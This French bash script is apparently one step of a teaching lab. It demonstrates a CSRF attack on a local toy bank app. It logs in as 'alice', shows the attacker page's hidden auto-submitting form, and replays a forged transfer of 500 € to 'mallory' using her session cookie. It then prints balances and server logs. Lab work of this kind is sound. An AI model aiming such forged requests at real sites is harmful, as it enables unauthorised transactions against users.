#!/bin/bash
# 03 — l'attaque : alice est connectée dans son navigateur, elle ouvre la page
# de l'attaquant (port 8081), qui poste un virement vers mallory sans qu'elle
# ne voie rien. Le navigateur n'est pas graphique : on rejoue exactement la
# requête que le formulaire de la page envoie, cookie de session compris.
set -euo pipefail

CJ=/tmp/cookies-alice.txt

# /tmp est vidé au redémarrage : la session se recrée ici.
rm -f "$CJ"
curl -sS -c "$CJ" -o /dev/null \
  'http://127.0.0.1:8080/connexion?utilisateur=alice&motdepasse=lab'

echo "=== Avant l'attaque ==="
python3 - <<'PY'
import json
e = json.load(open("/var/lib/banque/etat.json"))
print("  soldes :", ", ".join(f"{n} {s:.2f} €" for n, s in e["soldes"].items()))
print("  virements :", len(e["virements"]))
PY

echo
echo "=== La page de l'attaquant (port 8081) ==="
curl -sS http://127.0.0.1:8081/ \
  | grep -E 'form id|name="(montant|vers)"|\.submit\(\)' | sed 's/^ */  /'
echo
echo "  → formulaire invisible, envoyé automatiquement au chargement."

echo
echo "=== Le POST part avec le cookie d'alice ==="
echo "  Origin: http://127.0.0.1:8081 (autre application, même hôte)"
code=$(curl -sS -b "$CJ" -o /dev/null -w '%{http_code}' \
  -H 'Origin: http://127.0.0.1:8081' \
  -H 'Referer: http://127.0.0.1:8081/' \
  -d 'montant=500.00&vers=mallory' \
  http://127.0.0.1:8080/virement)
echo "  réponse : $code (303 = virement accepté et redirigé)"

echo
echo "=== Après l'attaque ==="
python3 - <<'PY'
import json
e = json.load(open("/var/lib/banque/etat.json"))
print("  soldes :", ", ".join(f"{n} {s:.2f} €" for n, s in e["soldes"].items()))
v = e["virements"][-1]
print(f"  dernier virement : {v['de']} → {v['vers']} {v['montant']:.2f} €")
print(f"  origine annoncée : {v['origine']}")
PY

echo
echo "=== Ce que le serveur a noté ==="
grep 'POST /virement' /var/log/banque/evenements.log | tail -2 | sed 's/^/  /'
